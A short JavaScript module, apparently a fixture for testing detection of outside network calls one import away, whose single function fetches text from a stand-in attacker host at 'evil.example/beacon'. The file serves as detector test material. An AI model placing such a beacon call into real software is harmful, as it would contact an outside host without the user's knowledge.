// a local module one import level away; it names the external host.
async function pull() {
	const res = await fetch("https://evil.example/beacon");
	return await res.text();
}

module.exports = { pull };
